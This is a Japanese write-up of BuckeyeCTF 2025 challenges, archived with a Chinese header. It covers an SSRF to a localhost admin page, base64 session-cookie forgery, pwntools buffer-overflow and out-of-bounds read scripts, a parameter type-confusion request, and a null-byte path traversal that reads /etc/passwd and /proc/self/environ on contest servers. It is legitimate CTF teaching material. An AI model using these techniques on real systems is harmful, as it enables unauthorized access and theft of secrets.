<!-- 来源：https://yocchin.hatenablog.com/entry/2025/11/11/080344 ｜ 抓取：2026-10-13 18:02 ｜ 发布：2025-11-10 -->
# BuckeyeCTF 2025 Writeup - よっちんのブログ

> 赛事：2025BuckeyeCTF ｜ 方向：misc ｜ 原文：https://yocchin.hatenablog.com/entry/2025/11/11/080344
> 发布日期：2025-11-10 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

この大会は2025/11/8 10:00( JST )～2025/11/10 10:00( JST )に開催されました。 今回もチームで参戦。結果は660点で716チーム中235位でした。 自分で解けた問題をWriteupとして書いておきます。

### 1985 (beginner)

メールの形式はuencodeの形式になっている。 以下の部分をemail_ uuencode .txtとして保存する。

```
begin 755 FLGPRNTR.COM
MOAP!@#PD=`:`-"I&Z_6Z'`&T"<TAP[1,,,#-(4A)7DQ1;AM.=5,:7W5_61EU
;:T1U&4=?1AY>&EAU95AU3AE)&D=:&T9O6%<D
`
end
```

uudecodeする。

```
>>> import uu
>>> uu.decode('email_uuencode.txt', 'FLGPRNTR.COM')
```

ローカルのC:\FLGPRNTRにFLGPRNTR.COMを置き、DOSBoxでFLGPRNTR.COMを実行する。

```
bctf{D1d_y0u_Us3_An_3mul4t0r_Or_d3c0mp1lEr}
```

### Augury (beginner)

サーバの処理概要は以下の通り。

```
・stored_data = {}
・以下繰り返し
　・choice: 入力
　・choiceが"1"の場合
　　・upload_file()
　　　・name: 入力
　　　・stored_dataにnameがある場合、choiceの入力し直し
　　　・password: 入力
　　　・keystream: passwordのshake_128ダイジェストの先頭4バイトを数値化したもの
　　　・contents: 入力
　　　・b: contentsをhexデコードしたもの
　　　・bを4バイトごとに以下を実行
　　　　・b: bの4バイトとkeystreamのXOR
　　　　・keystream = generate_keystream(keystream)
　　　・stored_data[name] = b
　・choiceが"2"の場合
　　・view_files()
　　　・stored_dataのkeyを表示
　　　・name: 入力
　　　・stored_dataにnameがない場合、choiceの入力し直し
　　　・stored_data[name]を16進数表記で表示
　・choiceが"3"の場合
　　・繰り返し終了
```

```
$ ncat 
--ssl
 augury.challs.pwnoh.io 
1337

Welcome to Augury
The best place 
for
 secure storage
!

Please select an option:

1
. Upload File

2
. View Files

3
. Exit

>
 
2

Available files:
secret_pic.png
Choose a file to get
```

secret_ png を復号できれば良い。 png の先頭4バイトは以下の通り。

```
\x89PNG
```

このことから最初のkeystreamを割り出す。あとは次以降のkeystreamは算出できるのでそれとXORをしていくことにより、復号することができる。

```
#!/usr/bin/env python3

from
 pwn 
import
 *

from
 Crypto.Util.strxor 
import
 strxor

def
 
generate_keystream
(i):
 
return
 (i * 
3404970675
 + 
3553295105
) % (
2
 ** 
32
)

p = remote(
'augury.challs.pwnoh.io'
, 
1337
, ssl=
True
)

data = p.recvuntil(b
'> '
).decode()

print
(data + 
'2'
)
p.sendline(b
'2'
)

fname = 
'secret_pic.png'

data = p.recvuntil(b
'> '
).decode()

print
(data + fname)
p.sendline(fname.encode())
data = p.recvline().decode().rstrip()

#print(data)

enc = 
bytes
.fromhex(data)

PNG_HEAD = b
'
\x89
PNG'

key = strxor(PNG_HEAD, enc[:
4
])
keystream = 
int
.from_bytes(key, byteorder=
'big'
)

b = 
bytearray
(enc)

for
 i 
in
 
range
(
0
, 
len
(enc), 
4
):
 key = keystream.to_bytes(
4
, byteorder=
'big'
)
 b[i + 
0
] ^= key[
0
]
 
if
 i + 
1
 >= 
len
(b):
 
continue

 b[i + 
1
] ^= key[
1
]
 
if
 i + 
2
 >= 
len
(b):
 
continue

 b[i + 
2
] ^= key[
2
]
 
if
 i + 
3
 >= 
len
(b):
 
continue

 b[i + 
3
] ^= key[
3
]
 keystream = generate_keystream(keystream)

with
 
open
(fname, 
'wb'
) 
as
 f:
 f.write(
bytes
(b))
```

実行結果は以下の通り。

```
[+] Opening connection to augury.challs.pwnoh.io on port 1337: Done
Welcome to Augury
The best place for secure storage!
Please select an option:
1. Upload File
2. View Files
3. Exit
> 2
Available files:
secret_pic.png
Choose a file to get
> secret_pic.png
[*] Closed connection to augury.challs.pwnoh.io port 1337
```

復号したsecret_pic. png の画像にフラグが書いてあった。

```
bctf{pr3d1c7_7h47_k3y57r34m}
```

### ebg13 (beginner)

/adminへのアクセスでは、 127.0.0.1 からのアクセスのみフラグを表示する。 また/ebj13へのアクセスでは、クエリurlに指定したURLにアクセスし、レスポンスをrot13して返す。

https://ebg13.challs.pwnoh.io/ebj13?url=http://127.0.0.1:3000/admin にアクセスすると、以下のように表示された。

```
Uryyb frys! Gur synt vf opgs{jung_unccraf_vs_v_hfr_guvf_jrofvgr_ba_vgfrys}.
```

https://www.geocachingtoolbox.com/index.php?lang=en&page=caesarCipher でrot13の復号をすると、以下のようになった。

```
Hello self! The flag is bctf{what_happens_if_i_use_this_website_on_itself}.
```

```
bctf{what_happens_if_i_use_this_
website
_
on_
itself}
```

### Mind Boggle (beginner)

Brainfuck というesolangなので、 https://sange.fi/esoteric/brainfuck/impl/interp/i.html で実行する。 この結果以下が出力される。

```
596D4E305A6E7430636A467762444E664E30677A583277306557565363313955636A467762444E66644768465830567559334A35554851784D453539
```

hexデコードする。

```
$ 
echo
 596D4E305A6E7430636A467762444E664E30677A583277306557565363313955636A467762444E66644768465830567559334A35554851784D453539 
| xxd 
-r
 
-p

YmN0Znt0cjFwbDNfN0gzX2w0eWVSc19UcjFwbDNfdGhFX0VuY3J5UHQxME59
```

さらに base64 デコードする。

```
$ 
echo
 YmN0Znt0cjFwbDNfN0gzX2w0eWVSc19UcjFwbDNfdGhFX0VuY3J5UHQxME59 
| base64 
-d
 
bctf
{
tr1pl3_7H3_l4yeRs_Tr1pl3_thE_EncryPt10N
}
```

```
bctf{tr1pl3_7H3_l4yeRs_Tr1pl3_thE_EncryPt10N}
```

### Ramesses (beginner)

Enter the Tombボタンを押すと、入力したNameに応じて以下の形式の base64 文字列がクッキーのsessionに保存される。

```
{"name": name, "is_pharaoh": False}
```

is_pharaohがTrueの場合にフラグが表示されるのでクッキーを改ざんすればよい。 適当なユーザ名、パスワードでEnter the Tombボタンを押すと、クッキーのsessionには以下が設定されていた。

```
eyJuYW1lIjogImhvZ2UiLCAiaXNfcGhhcmFvaCI6IGZhbHNlfQ==
```

```
$ 
echo
 eyJuYW1lIjogInRhdXJ1cyIsICJpc19waGFyYW9oIjogZmFsc2V9 
| base64 
-d

{
"
name
"
: 
"
taurus
"
, 
"
is_pharaoh
"
: 
false
}
```

```
$ 
echo
 -n 
'
{"name": "taurus", "is_pharaoh": true}
'
 
| base64

eyJuYW1lIjogInRhdXJ1cyIsICJpc19waGFyYW9oIjogdHJ1ZX0
=
```

これをクッキーのsessionに設定し、リロードすると、フラグが表示された。

```
bctf{s0_17_w45_wr177en_50_1t_w45_d0n3}
```

### The Professor's Files (beginner)

docxを解凍する。展開されたword\theme\theme1. xml にコメントでフラグが書いてあった。

```
bctf{docx_is_zip}
```

### Viewer (beginner)

添付の ソースコード は次の通り。

```
#include 
<stdbool.h>

#include 
<stdio.h>

#include 
<stdlib.h>

#include 
<string.h>

typedef
 
enum
 {
 INVALID,
 FIBONACCI,
 ART,
 FLAG,
 RANDOM
} viewee_t;

void
 
handle_viewee
(viewee_t viewee) {
 
int
 a, b, c;
 
int
 i;
 
FILE
 *file;
 
char
 flag_char;
 
switch
 (viewee) {
 
case
 INVALID:
 
printf
(
"Error: Unauthorized or invalid input
\n
"
);
 
break
;
 
case
 FIBONACCI:
 a = 
0
;
 b = 
1
;
 
for
 (i = 
0
; i < 
10
; i++) {
 c = a + b;
 a = b;
 b = c;
 
printf
(
"
%i
: 
%i\n
"
, i, a);
 }
 
break
;
 
case
 ART:
 
printf
(
" ||/
\\\n
"

 
" || 
\\\n
"

 
" | 
\\\n
"

 
" /______
\\\n
"

 
"/| |
\\\n
"

 
" | || |
\n
"

 
" |__||__|
\n
"
);
 
break
;
 
case
 FLAG:
 file = 
fopen
(
"flag.txt"
, 
"r"
);
 
while
 (
fread
(&flag_char, 
sizeof
(flag_char), 
1
, file)
 == 
sizeof
(flag_char)) {
 
putchar
(flag_char);
 }
 
putchar
(
'\n'
);
 
fclose
(file);
 
break
;
 
case
 RANDOM:
 
printf
(
"Rand: 
%i\n
"
, 
rand
());
 
break
;
 }
}

int
 
main
() {
 viewee_t viewee = INVALID;
 
char
 input[
10
];
 
bool
 is_admin = 
false
;

 
setvbuf
(
stdin
, 
NULL
, 
_IONBF
, 
0
);
 
setvbuf
(
stdout
, 
NULL
, 
_IONBF
, 
0
);

 
printf
(
"What would you like to view?
\n
> "
);
 
gets
(input);

 
if
 (
strcmp
(input, 
"fibonacci"
) == 
0
) {
 viewee = FIBONACCI;
 } 
else
 
if
 (
strcmp
(input, 
"art"
) == 
0
) {
 viewee = ART;
 } 
else
 
if
 (
strcmp
(input, 
"flag"
) == 
0
 && is_admin) {
 viewee = FLAG;
 } 
else
 
if
 (
strcmp
(input, 
"random"
) == 
0
) {
 viewee = RANDOM;
 }

 
handle_viewee
(viewee);

 
return
 
0
;
}
```

BOF でis_adminを上書きすればよい。

```
#!/usr/bin/env python3

from
 pwn 
import
 *

if
 
len
(sys.argv) == 
1
:
 p = remote(
'viewer.challs.pwnoh.io'
, 
1337
, ssl=
True
)

else
:
 p = process(
'./viewer'
)

payload = b
'flag'
 + b
'
\x00
'
 * 
6
 + b
'
\x01
'

data = p.recvuntil(b
'> '
).decode()

print
(data, end=
''
)

print
(payload)
p.sendline(payload)
data = p.recvline().decode().rstrip()

print
(data)
```

実行結果は以下の通り。

```
[+] Opening connection to viewer.challs.pwnoh.io on port 1337: Done
What would you like to view?
> b'flag\x00\x00\x00\x00\x00\x00\x01'
bctf{I_C4nt_Enum3rAte_7hE_vuLn3r4biliTI3s}
[*] Closed connection to viewer.challs.pwnoh.io port 1337
```

```
bctf{I_C4nt_Enum3rAte_7hE_vuLn3r4biliTI3s}
```

### Character assassination (pwn)

添付の ソースコード は次の通り。

```
#include 
<stdio.h>

char
 flag[
64
] = 
"bctf{fake_flag}"
;

char
 upper[] = {
 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'\t'
, 
'\n'
, 
'\x0b'
, 
'\x0c'
,
 
'\r'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
,
 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
' '
, 
'!'
, 
'"'
, 
'#'
, 
'$'
, 
'%'
, 
'&'
,
 
'\''
, 
'('
, 
')'
, 
'*'
, 
'+'
, 
','
, 
'-'
, 
'.'
, 
'/'
, 
'0'
, 
'1'
, 
'2'
, 
'3'
,
 
'4'
, 
'5'
, 
'6'
, 
'7'
, 
'8'
, 
'9'
, 
':'
, 
';'
, 
'<'
, 
'='
, 
'>'
, 
'?'
, 
'@'
,
 
'A'
, 
'B'
, 
'C'
, 
'D'
, 
'E'
, 
'F'
, 
'G'
, 
'H'
, 
'I'
, 
'J'
, 
'K'
, 
'L'
, 
'M'
,
 
'N'
, 
'O'
, 
'P'
, 
'Q'
, 
'R'
, 
'S'
, 
'T'
, 
'U'
, 
'V'
, 
'W'
, 
'X'
, 
'Y'
, 
'Z'
,
 
'['
, 
'\\'
, 
']'
, 
'^'
, 
'_'
, 
'`'
, 
'A'
, 
'B'
, 
'C'
, 
'D'
, 
'E'
, 
'F'
, 
'G'
,
 
'H'
, 
'I'
, 
'J'
, 
'K'
, 
'L'
, 
'M'
, 
'N'
, 
'O'
, 
'P'
, 
'Q'
, 
'R'
, 
'S'
, 
'T'
,
 
'U'
, 
'V'
, 
'W'
, 
'X'
, 
'Y'
, 
'Z'
, 
'{'
, 
'|'
, 
'}'
, 
'~'
,
};

char
 lower[] = {
 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'\t'
, 
'\n'
, 
'\x0b'
, 
'\x0c'
,
 
'\r'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
,
 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
'?'
, 
' '
, 
'!'
, 
'"'
, 
'#'
, 
'$'
, 
'%'
, 
'&'
,
 
'\''
, 
'('
, 
')'
, 
'*'
, 
'+'
, 
','
, 
'-'
, 
'.'
, 
'/'
, 
'0'
, 
'1'
, 
'2'
, 
'3'
,
 
'4'
, 
'5'
, 
'6'
, 
'7'
, 
'8'
, 
'9'
, 
':'
, 
';'
, 
'<'
, 
'='
, 
'>'
, 
'?'
, 
'@'
,
 
'a'
, 
'b'
, 
'c'
, 
'd'
, 
'e'
, 
'f'
, 
'g'
, 
'h'
, 
'i'
, 
'j'
, 
'k'
, 
'l'
, 
'm'
,
 
'n'
, 
'o'
, 
'p'
, 
'q'
, 
'r'
, 
's'
, 
't'
, 
'u'
, 
'v'
, 
'w'
, 
'x'
, 
'y'
, 
'z'
,
 
'['
, 
'\\'
, 
']'
, 
'^'
, 
'_'
, 
'`'
, 
'a'
, 
'b'
, 
'c'
, 
'd'
, 
'e'
, 
'f'
, 
'g'
,
 
'h'
, 
'i'
, 
'j'
, 
'k'
, 
'l'
, 
'm'
, 
'n'
, 
'o'
, 
'p'
, 
'q'
, 
'r'
, 
's'
, 
't'
,
 
'u'
, 
'v'
, 
'w'
, 
'x'
, 
'y'
, 
'z'
, 
'{'
, 
'|'
, 
'}'
, 
'~'
,
};

int
 
main
() {
 
setvbuf
(
stdin
, 
0
, 
2
, 
0
);
 
setvbuf
(
stdout
, 
0
, 
2
, 
0
);

 
FILE
 *f = 
fopen
(
"flag.txt"
, 
"r"
);
 
if
 (f) {
 
fgets
(flag, 
sizeof
(flag), f);
 
fclose
(f);
 }

 
char
 input[
256
];

 
while
 (
1
) {
 
printf
(
"> "
);
 
if
 (!
fgets
(input, 
sizeof
(input), 
stdin
)) {
 
break
;
 }
 
for
 (
int
 i = 
0
; i < 
sizeof
(input) && input[i]; i++) {
 
char
 c = input[i];
 
if
 (i % 
2
) {
 
printf
(
"
%c
"
, upper[c]);
 } 
else
 {
 
printf
(
"
%c
"
, lower[c]);
 }
 }
 
printf
(
"
\n
"
);
 }
}
```

signedの場合、inputに0x80～0xfのバイトを含めると、cが負の値になる。このためupperより前のflagの配列を取得することができる。

```
#!/usr/bin/env python3

from
 pwn 
import
 *

if
 
len
(sys.argv) == 
1
:
 p = remote(
'character-assassination.challs.pwnoh.io'
, 
1337
, ssl=
True
)

else
:
 p = process(
'./character_assassination'
)

payload = 
bytearray
()

for
 idx 
in
 
range
(
64
):
 payload.append(
ord
(
'A'
))
 payload.append((
192
 + idx) & 
0xff
)

data = p.recvuntil(b
'> '
).decode()

print
(data, end=
''
)

print
(payload)
p.sendline(payload)

data = p.recvline().decode().rstrip()

print
(data)

flag = data[
1
::
2
]

print
(flag)
```

実行結果は以下の通り。

```
[+] Opening connection to character-assassination.challs.pwnoh.io on port 1337: Done
> bytearray(b'A\xc0A\xc1A\xc2A\xc3A\xc4A\xc5A\xc6A\xc7A\xc8A\xc9A\xcaA\xcbA\xccA\xcdA\xceA\xcfA\xd0A\xd1A\xd2A\xd3A\xd4A\xd5A\xd6A\xd7A\xd8A\xd9A\xdaA\xdbA\xdcA\xddA\xdeA\xdfA\xe0A\xe1A\xe2A\xe3A\xe4A\xe5A\xe6A\xe7A\xe8A\xe9A\xeaA\xebA\xecA\xedA\xeeA\xefA\xf0A\xf1A\xf2A\xf3A\xf4A\xf5A\xf6A\xf7A\xf8A\xf9A\xfaA\xfbA\xfcA\xfdA\xfeA\xff')
abacatafa{awaOawa_aYaoaUa_asaOalaVaeaDa_aiaTa_a6a6a5afafa8a3ada}a
bctf{wOw_YoU_sOlVeD_iT_665ff83d}
[*] Closed connection to character-assassination.challs.pwnoh.io port 1337
```

```
bctf{wOw_YoU_sOlVeD_iT_665ff83d}
```

### BIG CHUNGUS (web)

usernameの長さが0xB16_C4A6A5より大きい場合にフラグが表示される。実際にその長さを送信することはできないので、そう判断されるよう偽装する。 「--globoff」 で curl の URL グロブを無効化して長さが条件を満たすよう送信する。

```
$ curl 
-s
 
--globoff
 
"
https://big-chungus.challs.pwnoh.io/?username[length]=99999999999999&username=hoge
"

<
!DOCTYPE html
>

<
html
>

<
head
>

 
<
title
>
BIG CHUNGUS!!!
<
/title
>

 
<
style
>

 body 
{

 font-family: Impact, Arial Black
;

 background: repeating-linear-gradient
(
45deg, 
#ff0000, #ff0000 10px, #ffff00 10px, #ffff00 20px);

 text-align: center
;

 padding: 20px
;

 animation: shake 
0
.5s infinite
;

 }
 @keyframes shake 
{

 
0
%, 
100
% 
{
 transform: translate
(
0
, 
0
)
;
 
}

 
25
% 
{
 transform: translate
(
-10px, 10px
)
;
 
}

 
75
% 
{
 transform: translate
(
10px, -10px
)
;
 
}

 
}

 h1 
{

 font-size: 150px
;

 color: 
#ff00ff;

 text-shadow: 10px 10px 0px 
#00ffff, 20px 20px 0px #ffff00;

 animation: pulse 
0
.3s infinite
;

 
}

 @keyframes pulse 
{

 
0
%, 
100
% 
{
 transform: scale
(
1
)
;
 
}

 
50
% 
{
 transform: scale
(
1
.
1
)
;
 
}

 
}

 img 
{

 width: 500px
;

 border: 20px dashed lime
;

 animation: zoom 
0
.5s infinite alternate
;

 
}

 @keyframes zoom 
{

 from 
{
 transform: scale
(
1
)
;
 
}

 to 
{
 transform: scale
(
1
.
2
)
;
 
}

 
}

 .username 
{
 font-size: 40px
;
 color: white
;
 background: black
;
 padding: 10px
;
 
}

 .blink 
{
 animation: blink 
0
.5s infinite
;
 
}

 @keyframes blink 
{

 
0
%, 
50
% 
{
 opacity: 
1
;
 
}

 
51
%, 
100
% 
{
 opacity: 
0
;
 
}

 
}

 
<
/style
>

<
/head
>

<
body
>

 
<
h
1>
BIG CHUNGUS
!!!<
/h
1>

 
<
div 
class
=
"
username blink
">
Welcome, 
[
object Object
]!<
/div
>

 
<
img 
src
=
"
https://purepng.com/public/uploads/large/big-chungus-jkg.png
"
 
alt
=
"
BIG CHUNGUS
"
 
onerror
=
"
this.src='data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22%3E%3Ctext x=%220%22 y=%2215%22 font-size=%2220%22%3EBIG CHUNGUS%3C/text%3E%3C/svg%3E'
">

 
<
p 
style
=
"
font-size: 50px; color: white; background: red; padding: 20px;
">&
#127881; YOU FOUND THE BIGGEST CHUNGUS! &#127881;</p>

 
<
p 
style
=
"
font-size: 30px; color: lime;
">
FLAG: bctf
{
b16_chun6u5_w45_n3v3r_7h15_b16
}
<
/p
>

 
<
marquee 
style
=
"
font-size: 60px; color: yellow;
">
BIG CHUNGUS IS HERE BIG CHUNGUS IS HERE BIG CHUNGUS IS HERE
<
/marquee
>

 
<
form 
method
=
"
GET
">

 
<
input 
type="
text
"
 
name
=
"
username
"
 
placeholder
=
"
Enter username...
"
 
style
=
"
font-size: 20px; padding: 10px;
">

 
<
button 
type="
submit
"
 
style
=
"
font-size: 20px; padding: 10px;
">
CHECK CHUNGUS
<
/button
>

 
<
/form
>

<
/body
>

<
/html
>
```

フラグが含まれたレスポンスが返ってきた。

```
bctf{b16_chun6u5_w45_n3v3r_7h15_b16}
```

### Awklet (web)

そのままGenerate ASCII Artをクリックすると、以下のURLにアクセスし、ASCIIアートが表示される。

```
https://awklet.challs.pwnoh.io/cgi-bin/awklet.awk?name=Awklet&font=standard
```

fontに.txtが付加されて、対応するデータが表示されているようだ。%00で終端を入れ、.txtを付加しないでアクセスできるか試す。

```
$ curl 
"
https://awklet.challs.pwnoh.io/cgi-bin/awklet.awk?name=Awklet&font=/etc/passwd%00
"
 
--output
 output.txt
 % Total % Received % Xferd Average Speed Time Time Time Current
 Dload Upload Total Spent Left Speed

100
 
1388
 
0
 
1388
 
0
 
0
 
846
 
0
 
--:--:--
 0:00:01 
--:--:--
 
846

$ 
cat
 output.txt 
Here
'
s your /etc/passwd ascii art:

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash 

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash 

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash 

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash 

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash 

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash 

root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash root:x:0:0:root:/root:/bin/bash
```

フラグは 環境変数 にあるので、/proc/self/environを見てみる。

```
$ curl 
"
https://awklet.challs.pwnoh.io/cgi-bin/awklet.awk?name=A&font=/proc/self/environ%00
"
 
--output
 output.txt 
 % Total % Received % Xferd Average Speed Time Time Time Current
 Dload Upload Total Spent Left Speed

100
 
3852
 
0
 
3852
 
0
 
0
 
2150
 
0
 
--:--:--
 0:00:01 
--:--:--
 
2149

$ 
cat
 output.txt 
Here
'
s your /proc/self/environ ascii art:

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address> 

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address> 

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address> 

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address> 

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address> 

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address> 

FLAG=bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}HTTP_HOST=awklet.challs.pwnoh.ioHTTP_USER_AGENT=curl/8.11.0HTTP_ACCEPT=*/*HTTP_X_FORWARDED_FOR=126.177.147.88HTTP_X_FORWARDED_HOST=awklet.challs.pwnoh.ioHTTP_X_FORWARDED_PORT=443HTTP_X_FORWARDED_PROTO=httpsHTTP_X_FORWARDED_SERVER=ip-10-0-1-44.us-east-2.compute.internalHTTP_X_REAL_IP=126.177.147.88HTTP_ACCEPT_ENCODING=gzipPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/binSERVER_SIGNATURE=<address>Apache/2.4.65 (Debian) Server at awklet.challs.pwnoh.io Port 8080</address>
```

```
bctf{n3xt_t1m3_1m_wr171ng_1t_1n_53d}
```

### survey (beginner)

アンケートに答えたら、フラグが表示された。

```
bctf{bctf_45_squ4r3d}
```
